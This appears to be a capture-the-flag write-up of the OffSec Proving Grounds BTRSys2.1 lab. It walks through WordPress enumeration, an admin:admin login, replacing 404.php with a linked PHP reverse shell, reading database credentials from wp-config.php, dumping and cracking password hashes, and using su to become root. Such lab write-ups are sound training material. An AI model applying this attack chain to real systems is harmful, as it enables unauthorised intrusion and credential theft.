---
title: "OffSec PG BTRSys2.1 Writeup | Prom3thean"
description: "An Offensive Security Proving Grounds BTRSys2.1 walkthrough covering anonymous service discovery, WordPress enumeration, weak admin credentials, PHP reverse shell exploitation, MySQL credential discovery, password hash cracking, and root privilege escalation."
head:
  - - meta
    - property: og:type
      content: article
  - - meta
    - property: og:site_name
      content: Prom3thean
  - - meta
    - property: og:title
      content: "OffSec PG BTRSys2.1 Writeup | Prom3thean"
  - - meta
    - property: og:description
      content: "An Offensive Security Proving Grounds BTRSys2.1 walkthrough covering anonymous service discovery, WordPress enumeration, weak admin credentials, PHP reverse shell exploitation, MySQL credential discovery, password hash cracking, and root privilege escalation."
---

# OffSec PG - BTRSys2.1

## Recon

### Nmap

Nmap revels three open TCP ports, `21 (FTP)`, `22 (SSH)`, `80 (HTTP)`.
```bash
nmap -p- -sCV 192.168.241.50  
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-28 01:19 EST
Nmap scan report for 192.168.241.50
Host is up (0.12s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.45.154
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 5
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 8a:6c:42:f3:3d:98:83:49:71:94:d8:12:98:86:d9:ea (RSA)
|   256 3b:ed:c9:0f:b4:1b:be:4d:da:73:80:b0:40:0c:f2:ab (ECDSA)
|_  256 e3:ac:48:6b:43:14:44:db:2b:8d:05:b5:71:0a:bb:34 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 1 disallowed entry 
|_Hackers
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.18 (Ubuntu)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.09 seconds
```

### FTP
`FTP` anonymous login successful. But there was no  files.
```bash
ftp 192.168.241.50           
Connected to 192.168.241.50 (192.168.241.50).
220 (vsFTPd 3.0.3)
Name (192.168.241.50:prom3thean): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
227 Entering Passive Mode (192,168,241,50,49,176).
150 Here comes the directory listing.
226 Directory send OK.
ftp> 
```

### Port 80 (HTTP) 

![](assets/BTRSys2.1/file-20261228012053711.png)

#### robots.txt

`robots.txt` file revels a directory `/wordpress`

![](assets/BTRSys2.1/file-20261228012436340.png)

#### /wordpress

![](assets/BTRSys2.1/file-20261228012504426.png)


### wpscan

I ran `wpscan` and identified two users, `btrisk` and `admin`

```bash
wpscan -e u --url http://192.168.241.50/wordpress

```

![](assets/BTRSys2.1/file-20261228012726537.png)


#### /wp-login.php

I tried several common passwords for admin user and was able to login successfully using `admin:admin` credentials

![](assets/BTRSys2.1/file-20261228012936550.png)


![](assets/BTRSys2.1/file-20261228012906603.png)


## Shell as www-data
If we have admin access to a `wordpress` instance, we can achieve `RCE` either by installing a malicious plugin or by modifying a PHP file like `404.php`. So I went with second approach and replaced `404.php` with a PHP reverse shell by [PentestMonkey](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php).

![](assets/BTRSys2.1/file-20261228013401689.png)


Then I started a listener and visited `http://192.168.241.50/wordpress/wp-content/themes/twentyfourteen/404.php` to trigger the reverse shell.This gave me a shell as `www-data`.


![](assets/BTRSys2.1/file-20261228013727564.png)


## Privilege Escalation via Credentials Discovery

I retrieved MySQL database credentials from the `wp-config.php` file.

```bash
www-data@lab-pg-20-ubuntu16-btrsys-247-191:/var/www/html/wordpress$ cat wp-config.php

<SNIP>
define('DB_NAME', 'wordpress');

/** MySQL database username */
define('DB_USER', 'root');

/** MySQL database password */
define('DB_PASSWORD', '<REDACTED>');

/** MySQL hostname */
define('DB_HOST', 'localhost');
```

Then I authenticated to MySQL using discovered credentials .

```bash
www-data@lab-pg-20-ubuntu16-btrsys-247-191:/$ mysql -u root -p
Enter password: 


mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| deneme             |
| mysql              |
| performance_schema |
| phpmyadmin         |
| sys                |
| wordpress          |
+--------------------+
7 rows in set (0.01 sec)


mysql> use wordpress;

mysql> show tables;
+----------------------------+
| Tables_in_wordpress        |
+----------------------------+
| wp_abtest_experiments      |
| wp_abtest_goal_hits        |
| wp_abtest_goals            |
| wp_abtest_ip_filters       |
| wp_abtest_variation_views  |
| wp_abtest_variations       |
| wp_commentmeta             |
| wp_comments                |
| wp_links                   |
| wp_masta_campaign          |
| wp_masta_cronapi           |
| wp_masta_list              |
| wp_masta_reports           |
| wp_masta_responder         |
| wp_masta_responder_reports |
| wp_masta_settings          |
| wp_masta_subscribers       |
| wp_masta_support           |
| wp_options                 |
| wp_postmeta                |
| wp_posts                   |
| wp_term_relationships      |
| wp_term_taxonomy           |
| wp_terms                   |
| wp_usermeta                |
| wp_users                   |
+----------------------------+
26 rows in set (0.00 sec)


mysql> select user_login,user_pass from wp_users;
+------------+----------------------------------+
| user_login | user_pass                        |
+------------+----------------------------------+
| root       | <REDACTED> |
| admin      | 21232f297a57a5a743894a0e4a801fc3 |
+------------+----------------------------------+
```

I extracted root and admin user password hashes from wordpress database.Then I used [crackstation](https://crackstation.net) to crack them online and successfully authenticate as root using cracked password.

![](assets/BTRSys2.1/file-20261228030817416.png)


```bash
www-data@lab-pg-20-ubuntu16-btrsys-247-191:/$ su root
Password: 
root@lab-pg-20-ubuntu16-btrsys-247-191:/# cd
root@lab-pg-20-ubuntu16-btrsys-247-191:~# ls
proof.txt  set-net.sh
root@lab-pg-20-ubuntu16-btrsys-247-191:~# cat proof.txt 
<REDACTED>
```